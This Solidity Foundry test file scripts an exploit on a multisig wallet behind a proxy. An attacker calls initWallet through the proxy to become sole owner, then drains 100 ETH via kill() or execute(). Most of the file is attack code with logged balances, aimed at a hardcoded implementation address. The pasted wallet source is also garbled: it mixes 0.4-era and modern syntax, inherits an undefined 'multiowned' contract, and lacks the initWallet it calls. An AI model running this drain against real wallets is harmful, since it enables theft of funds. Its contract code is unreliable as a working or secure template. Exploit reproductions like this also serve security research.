// SPDX-License-Identifier: MIT
pragma solidity ^0.4.20;

import "forge-std/Test.sol";

// Minimal interface to call the Wallet impl through proxy
interface IWallet {
    function initWallet(address[] calldata _owners, uint _required, uint _daylimit) external;
    function kill(address _to) external;
    function execute(address _to, uint _value, bytes calldata _data) external returns (bytes32);
    function confirm(bytes32 _h) external returns (bool);
    function m_required() external view returns (uint);
    function m_numOwners() external view returns (uint);
    function isOwner(address _addr) external view returns (bool);
}

// Minimal Wallet impl — paste the real Wallet source here
// For test purposes we replicate just enough
contract WalletImpl {
    // paste the full Wallet contract source here
    // (the one from the document you shared)
    // TYPES

    // struct for the status of a pending operation.
    struct PendingState {
        uint yetNeeded;
        uint ownersDone;
        uint index;
    }

    // EVENTS

    // this contract only has five types of events: it can accept a confirmation, in which case
    // we record owner and operation (hash) alongside it.
    event Confirmation(address owner, bytes32 operation);
    event Revoke(address owner, bytes32 operation);
    // some others are in the case of an owner changing.
    event OwnerChanged(address oldOwner, address newOwner);
    event OwnerAdded(address newOwner);
    event OwnerRemoved(address oldOwner);
    // the last one is emitted if the required signatures change
    event RequirementChanged(uint newRequirement);

    // MODIFIERS

    // simple single-sig function modifier.
    modifier onlyowner {
        if (isOwner(tx.origin))
            _;
    }
    // multi-sig function modifier: the operation must have an intrinsic hash in order
    // that later attempts can be realised as the same underlying operation and
    // thus count as confirmations.
    modifier onlymanyowners(bytes32 _operation) {
        if (confirmAndCheck(_operation))
            _;
    }

    // METHODS

    // constructor is given number of sigs required to do protected "onlymanyowners" transactions
    // as well as the selection of addresses capable of confirming them.
    function multiowned(address[] _owners, uint _required) {
        m_numOwners = _owners.length + 1;
        m_owners[1] = uint(tx.origin);
        m_ownerIndex[uint(tx.origin)] = 1;
        for (uint i = 0; i < _owners.length; ++i)
        {
            m_owners[2 + i] = uint(_owners[i]);
            m_ownerIndex[uint(_owners[i])] = 2 + i;
        }
        m_required = _required;
    }
    
    // Revokes a prior confirmation of the given operation
    function revoke(bytes32 _operation) external {
        uint ownerIndex = m_ownerIndex[uint(tx.origin)];
        // make sure they're an owner
        if (ownerIndex == 0) return;
        uint ownerIndexBit = 2**ownerIndex;
        var pending = m_pending[_operation];
        if (pending.ownersDone & ownerIndexBit > 0) {
            pending.yetNeeded++;
            pending.ownersDone -= ownerIndexBit;
            Revoke(tx.origin, _operation);
        }
    }
    
    // Replaces an owner `_from` with another `_to`.
    function changeOwner(address _from, address _to) onlymanyowners(sha3(msg.data, block.number)) external {
        if (isOwner(_to)) return;
        uint ownerIndex = m_ownerIndex[uint(_from)];
        if (ownerIndex == 0) return;

        clearPending();
        m_owners[ownerIndex] = uint(_to);
        m_ownerIndex[uint(_from)] = 0;
        m_ownerIndex[uint(_to)] = ownerIndex;
        OwnerChanged(_from, _to);
    }
    
    function addOwner(address _owner) onlymanyowners(sha3(msg.data, block.number)) external {
        if (isOwner(_owner)) return;

        clearPending();
        if (m_numOwners >= c_maxOwners)
            reorganizeOwners();
        if (m_numOwners >= c_maxOwners)
            return;
        m_numOwners++;
        m_owners[m_numOwners] = uint(_owner);
        m_ownerIndex[uint(_owner)] = m_numOwners;
        OwnerAdded(_owner);
    }
    
    function removeOwner(address _owner) onlymanyowners(sha3(msg.data, block.number)) external {
        uint ownerIndex = m_ownerIndex[uint(_owner)];
        if (ownerIndex == 0) return;
        if (m_required > m_numOwners - 1) return;

        m_owners[ownerIndex] = 0;
        m_ownerIndex[uint(_owner)] = 0;
        clearPending();
        reorganizeOwners(); //make sure m_numOwner is equal to the number of owners and always points to the optimal free slot
        OwnerRemoved(_owner);
    }
    
    function changeRequirement(uint _newRequired) onlymanyowners(sha3(msg.data, block.number)) external {
        if (_newRequired > m_numOwners) return;
        m_required = _newRequired;
        clearPending();
        RequirementChanged(_newRequired);
    }
    
    function isOwner(address _addr) returns (bool) {
        return m_ownerIndex[uint(_addr)] > 0;
    }
    
    function hasConfirmed(bytes32 _operation, address _owner) constant returns (bool) {
        var pending = m_pending[_operation];
        uint ownerIndex = m_ownerIndex[uint(_owner)];

        // make sure they're an owner
        if (ownerIndex == 0) return false;

        // determine the bit to set for this owner.
        uint ownerIndexBit = 2**ownerIndex;
        if (pending.ownersDone & ownerIndexBit == 0) {
            return false;
        } else {
            return true;
        }
    }
    
    // INTERNAL METHODS

    function confirmAndCheck(bytes32 _operation) internal returns (bool) {
        // determine what index the present sender is:
        uint ownerIndex = m_ownerIndex[uint(tx.origin)];
        // make sure they're an owner
        if (ownerIndex == 0) return;

        var pending = m_pending[_operation];
        // if we're not yet working on this operation, switch over and reset the confirmation status.
        if (pending.yetNeeded == 0) {
            // reset count of confirmations needed.
            pending.yetNeeded = m_required;
            // reset which owners have confirmed (none) - set our bitmap to 0.
            pending.ownersDone = 0;
            pending.index = m_pendingIndex.length++;
            m_pendingIndex[pending.index] = _operation;
        }
        // determine the bit to set for this owner.
        uint ownerIndexBit = 2**ownerIndex;
        // make sure we (the message sender) haven't confirmed this operation previously.
        if (pending.ownersDone & ownerIndexBit == 0) {
            Confirmation(tx.origin, _operation);
            // ok - check if count is enough to go ahead.
            if (pending.yetNeeded <= 1) {
                // enough confirmations: reset and run interior.
                delete m_pendingIndex[m_pending[_operation].index];
                delete m_pending[_operation];
                return true;
            }
            else
            {
                // not enough: record that this owner in particular confirmed.
                pending.yetNeeded--;
                pending.ownersDone |= ownerIndexBit;
            }
        }
    }

    function reorganizeOwners() private returns (bool) {
        uint free = 1;
        while (free < m_numOwners)
        {
            while (free < m_numOwners && m_owners[free] != 0) free++;
            while (m_numOwners > 1 && m_owners[m_numOwners] == 0) m_numOwners--;
            if (free < m_numOwners && m_owners[m_numOwners] != 0 && m_owners[free] == 0)
            {
                m_owners[free] = m_owners[m_numOwners];
                m_ownerIndex[m_owners[free]] = free;
                m_owners[m_numOwners] = 0;
            }
        }
    }
    
    function clearPending() internal {
        uint length = m_pendingIndex.length;
        for (uint i = 0; i < length; ++i)
            if (m_pendingIndex[i] != 0)
                delete m_pending[m_pendingIndex[i]];
        delete m_pendingIndex;
    }
        
    // FIELDS

    // the number of owners that must confirm the same operation before it is run.
    uint public m_required;
    // pointer used to find a free slot in m_owners
    uint public m_numOwners;
    
    // list of owners
    uint[256] m_owners;
    uint constant c_maxOwners = 250;
    // index on the list of owners to allow reverse lookup
    mapping(uint => uint) m_ownerIndex;
    // the ongoing operations.
    mapping(bytes32 => PendingState) m_pending;
    bytes32[] m_pendingIndex;
}

// inheritable "property" contract that enables methods to be protected by placing a linear limit (specifiable)
// on a particular resource per calendar day. is multiowned to allow the limit to be altered. resource that method
// uses is specified in the modifier.
contract daylimit is multiowned {

    // MODIFIERS

    // simple modifier for daily limit.
    modifier limitedDaily(uint _value) {
        if (underLimit(_value))
            _
    }

    // METHODS

    // constructor - stores initial daily limit and records the present day's index.
    function daylimit(uint _limit) {
        m_dailyLimit = _limit;
        m_lastDay = today();
    }
    // (re)sets the daily limit. needs many of the owners to confirm. doesn't alter the amount already spent today.
    function setDailyLimit(uint _newLimit) onlymanyowners(sha3(msg.data, block.number)) external {
        m_dailyLimit = _newLimit;
    }
    // (re)sets the daily limit. needs many of the owners to confirm. doesn't alter the amount already spent today.
    function resetSpentToday() onlymanyowners(sha3(msg.data, block.number)) external {
        m_spentToday = 0;
    }
    
    // INTERNAL METHODS
    
    // checks to see if there is at least `_value` left from the daily limit today. if there is, subtracts it and
    // returns true. otherwise just returns false.
    function underLimit(uint _value) internal onlyowner returns (bool) {
        // reset the spend limit if we're on a different day to last time.
        if (today() > m_lastDay) {
            m_spentToday = 0;
            m_lastDay = today();
        }
        // check to see if there's enough left - if so, subtract and return true.
        if (m_spentToday + _value >= m_spentToday && m_spentToday + _value <= m_dailyLimit) {
            m_spentToday += _value;
            return true;
        }
        return false;
    }
    // determines today's index.
    function today() private constant returns (uint) { return now / 1 days; }

    // FIELDS

    uint public m_dailyLimit;
    uint public m_spentToday;
    uint public m_lastDay;
}

// interface contract for multisig proxy contracts; see below for docs.
contract multisig {

    // EVENTS

    // logged events:
    // Funds has arrived into the wallet (record how much).
    event Deposit(address from, uint value);
    // Single transaction going out of the wallet (record who signed for it, how much, and to whom it's going).
    event SingleTransact(address owner, uint value, address to, bytes data);
    // Multi-sig transaction going out of the wallet (record who signed for it last, the operation hash, how much, and to whom it's going).
    event MultiTransact(address owner, bytes32 operation, uint value, address to, bytes data);
    // Confirmation still needed for a transaction.
    event ConfirmationNeeded(bytes32 operation, address initiator, uint value, address to, bytes data);
    
    // FUNCTIONS
    
    // TODO: document
    function changeOwner(address _from, address _to) external;
    function execute(address _to, uint _value, bytes _data) external returns (bytes32);
    function confirm(bytes32 _h) returns (bool);
}

// usage:
// bytes32 h = Wallet(w).from(oneOwner).transact(to, value, data);
// Wallet(w).from(anotherOwner).confirm(h);
contract Wallet is multisig, multiowned, daylimit {

    uint public version = 2;

    // TYPES

    // Transaction structure to remember details of transaction lest it need be saved for a later call.
    struct Transaction {
        address to;
        uint value;
        bytes data;
    }

    // METHODS

    // constructor - just pass on the owner array to the multiowned and
    // the limit to daylimit
    function Wallet(address[] _owners, uint _required, uint _daylimit)
            multiowned(_owners, _required) daylimit(_daylimit) {
    }
    
    // kills the contract sending everything to `_to`.
    function kill(address _to) onlymanyowners(sha3(msg.data, block.number)) external {
        suicide(_to);
    }
    
    // gets called when no other function matches
    function() {
        // just being sent some cash?
        if (msg.value > 0)
            Deposit(tx.origin, msg.value);
    }
    
    // Outside-visible transact entry point. Executes transacion immediately if below daily spend limit.
    // If not, goes into multisig process. We provide a hash on return to allow the sender to provide
    // shortcuts for the other confirmations (allowing them to avoid replicating the _to, _value
    // and _data arguments). They still get the option of using them if they want, anyways.
    function execute(address _to, uint _value, bytes _data) external onlyowner returns (bytes32 _r) {
        // first, take the opportunity to check that we're under the daily limit.
        if (underLimit(_value)) {
            SingleTransact(tx.origin, _value, _to, _data);
            // yes - just execute the call.
            _to.call.value(_value)(_data);
            return 0;
        }
        // determine our operation hash.
        _r = sha3(msg.data, block.number);
        if (!confirm(_r) && m_txs[_r].to == 0) {
            m_txs[_r].to = _to;
            m_txs[_r].value = _value;
            m_txs[_r].data = _data;
            ConfirmationNeeded(_r, tx.origin, _value, _to, _data);
        }
    }
    
    // confirm a transaction through just the hash. we use the previous transactions map, m_txs, in order
    // to determine the body of the transaction from the hash provided.
    function confirm(bytes32 _h) onlymanyowners(_h) returns (bool) {
        if (m_txs[_h].to != 0) {
            m_txs[_h].to.call.value(m_txs[_h].value)(m_txs[_h].data);
            MultiTransact(tx.origin, _h, m_txs[_h].value, m_txs[_h].to, m_txs[_h].data);
            delete m_txs[_h];
            return true;
        }
    }
    
    // INTERNAL METHODS
    
    function clearPending() internal {
        uint length = m_pendingIndex.length;
        for (uint i = 0; i < length; ++i)
            delete m_txs[m_pendingIndex[i]];
        super.clearPending();
    }

    // FIELDS

    // pending transactions we have at present.
    mapping (bytes32 => Transaction) m_txs;
}

contract WalletProxyExploitTest is Test {

    bytes constant PROXY_BYTECODE = hex"3660008037602060003660003473273930d21e01ee25e4c219b63259d214872220a261235a5a03f21560015760206000f3";
    address constant IMPL = 0x273930d21e01eE25e4c219b63259d214872220a2;

    address payable proxy;
    address payable attacker;

    function setUp() public {
        attacker = payable(makeAddr("attacker"));
        vm.deal(attacker, 1 ether);

        // deploy proxy
        bytes memory code = PROXY_BYTECODE;
        address p;
        assembly {
            p := create(0, add(code, 0x20), mload(code))
        }
        require(p != address(0), "proxy deploy failed");
        proxy = payable(p);

        // fund proxy with 100 ETH
        vm.deal(proxy, 100 ether);

        // deploy real Wallet impl at hardcoded address
        WalletImpl impl = new WalletImpl();
        vm.etch(IMPL, address(impl).code);

        console.log("Proxy    :", proxy);
        console.log("Impl     :", IMPL);
        console.log("Attacker :", attacker);
        console.log("Proxy balance: 100 ETH");
    }

    // ============================================================
    // THE ATTACK
    // Step 1 — call initWallet through proxy
    //          sets attacker as owner in PROXY storage
    // Step 2 — call kill(attacker) through proxy
    //          suicide runs in proxy context
    //          100 ETH drained to attacker
    // ============================================================
    function test_InitThenKill() public {
        vm.startPrank(attacker);

        // --------------------------------------------------------
        // STEP 1 — initialize the wallet state in proxy's storage
        // attacker sets themselves as the sole owner
        // --------------------------------------------------------
        console.log("\n=== STEP 1: Initialize wallet in proxy storage ===");

        address[] memory owners = new address[](0); // no extra owners
        uint required = 1;
        uint daylimit = 0;

        // calldata for initWallet([], 1, 0)
        bytes memory initData = abi.encodeWithSignature(
            "initWallet(address[],uint256,uint256)",
            owners,
            required,
            daylimit
        );

        // send through proxy — CALLCODE runs initWallet in proxy context
        // tx.origin = attacker → attacker becomes m_owners[1]
        (bool ok1,) = proxy.call(initData);
        assertTrue(ok1, "initWallet should succeed");

        // verify attacker is now owner in proxy's storage
        bytes memory checkData = abi.encodeWithSignature(
            "isOwner(address)", attacker
        );
        (bool ok2, bytes memory ret) = proxy.call(checkData);
        assertTrue(ok2);
        bool attackerIsOwner = abi.decode(ret, (bool));
        console.log("Attacker is owner:", attackerIsOwner);
        assertTrue(attackerIsOwner, "attacker must be owner");

        // --------------------------------------------------------
        // STEP 2 — call kill(attacker) through proxy
        // onlymanyowners: m_required=1, tx.origin=attacker=owner
        // block.number hash needs only 1 confirmation = works
        // suicide(attacker) runs on PROXY
        // --------------------------------------------------------
        console.log("\n=== STEP 2: Call kill() through proxy ===");

        uint attackerBefore = attacker.balance;
        uint proxyBefore    = proxy.balance;
        console.log("Attacker before:", attackerBefore / 1e18, "ETH");
        console.log("Proxy before   :", proxyBefore    / 1e18, "ETH");

        bytes memory killData = abi.encodeWithSignature(
            "kill(address)", attacker
        );

        // this is the killing blow
        // CALLCODE → kill() → suicide(attacker) on proxy
        (bool ok3,) = proxy.call(killData);
        console.log("Kill call ok:", ok3);

        console.log("\n=== RESULT ===");
        console.log("Attacker after:", attacker.balance / 1e18, "ETH");
        console.log("Proxy after   :", proxy.balance    / 1e18, "ETH");
        console.log("Drained       :", (attacker.balance - attackerBefore) / 1e18, "ETH");

        assertEq(proxy.balance,    0,          "proxy fully drained");
        assertEq(attacker.balance, 101 ether,  "attacker has 101 ETH");

        vm.stopPrank();
        console.log("\n=== 100 ETH DRAINED VIA WALLET KILL() ===");
    }

    // ============================================================
    // BONUS — execute() direct drain without kill
    // After owning the wallet, drain via execute() instead
    // proxy survives but is emptied
    // ============================================================
    function test_ExecuteDrain() public {
        vm.startPrank(attacker);

        // Step 1 — init wallet (same as above)
        address[] memory owners = new address[](0);
        (bool ok1,) = proxy.call(abi.encodeWithSignature(
            "initWallet(address[],uint256,uint256)",
            owners, uint(1), uint(100 ether)  // set daily limit = 100 ETH
        ));
        assertTrue(ok1);

        uint attackerBefore = attacker.balance;
        console.log("Proxy balance before:", proxy.balance / 1e18, "ETH");

        // Step 2 — execute(attacker, 100 ETH, "")
        // underLimit(100 ETH) → true (daily limit = 100 ETH)
        // SingleTransact fires, ETH sent to attacker
        // proxy survives unlike kill()
        (bool ok2,) = proxy.call(abi.encodeWithSignature(
            "execute(address,uint256,bytes)",
            attacker,
            100 ether,
            ""
        ));
        assertTrue(ok2, "execute should succeed");

        console.log("Attacker gained:", (attacker.balance - attackerBefore) / 1e18, "ETH");
        console.log("Proxy balance after:", proxy.balance / 1e18, "ETH");

        assertEq(proxy.balance, 0);
        assertGt(attacker.balance, attackerBefore);

        vm.stopPrank();
    }
}